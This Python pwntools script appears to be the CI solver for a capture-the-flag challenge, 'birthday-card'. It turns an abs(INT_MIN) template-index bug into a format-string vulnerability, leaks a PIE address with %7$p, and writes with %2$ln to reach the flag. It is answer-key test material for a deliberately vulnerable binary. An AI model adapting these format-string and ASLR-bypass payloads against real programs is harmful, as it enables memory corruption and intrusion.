#!/usr/bin/env python3
# CI exploit for birthday-card (format string + PIE).
#
# choose_template() computes `globals.template = abs(choice-1) % 6`. With
# choice = -2147483647, choice-1 is INT_MIN and abs(INT_MIN) stays negative, so
# template becomes -2. standard_card() then does printf(templates[-2], name,
# age); templates[-2] aliases globals.name, so our name buffer is used as the
# format string, with globals.age (an attacker-set long) as the %2$ argument.
#
# 1. Leak %7$p (a PIE return address) to defeat ASLR.
# 2. Point globals.age at &globals.template and write 1337 with %2$ln.
# 3. Generate again: template==1337 reaches premium_card(), which prints the flag.
import sys

from pwn import ELF, remote, process

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 50000

elf = ELF("/handout/container/birthday-card", checksec=False)
GLOBALS = elf.symbols["globals"]        # struct base (PIE offset)
TEMPLATE = GLOBALS + 0x10               # globals.template, index 2 of {age,name,template}
LEAK_OFF = 0x1662                       # PIE offset of the %7$ return address (fixed in this handout)

io = remote(HOST, PORT)


def set_recipient(name, age):
    io.recvuntil(b"4. Exit")
    io.sendline(b"1")
    io.sendline(name)
    io.sendline(str(age).encode())


def generate():
    io.recvuntil(b"4. Exit")
    io.sendline(b"3")


# template -> -2
set_recipient(b"%7$p", 5)
io.recvuntil(b"4. Exit")
io.sendline(b"2")
io.recvuntil(b"Please choose a template")
io.sendline(b"-2147483647")

# leak PIE base (the card body is just the printed %7$p pointer)
generate()
io.recvuntil(b"enjoy!\n")
leak = int(io.recvline().strip(), 16)
base = leak - LEAK_OFF

# write 1337 to globals.template via globals.age pointer
set_recipient(b"%1$01337x%2$ln", base + TEMPLATE)
generate()                              # writes template=1337 during the printf
generate()                              # template==1337 -> premium_card prints flag

io.recvuntil(b"premium birthday card")
print(io.recvall(timeout=10).decode(errors="replace"))
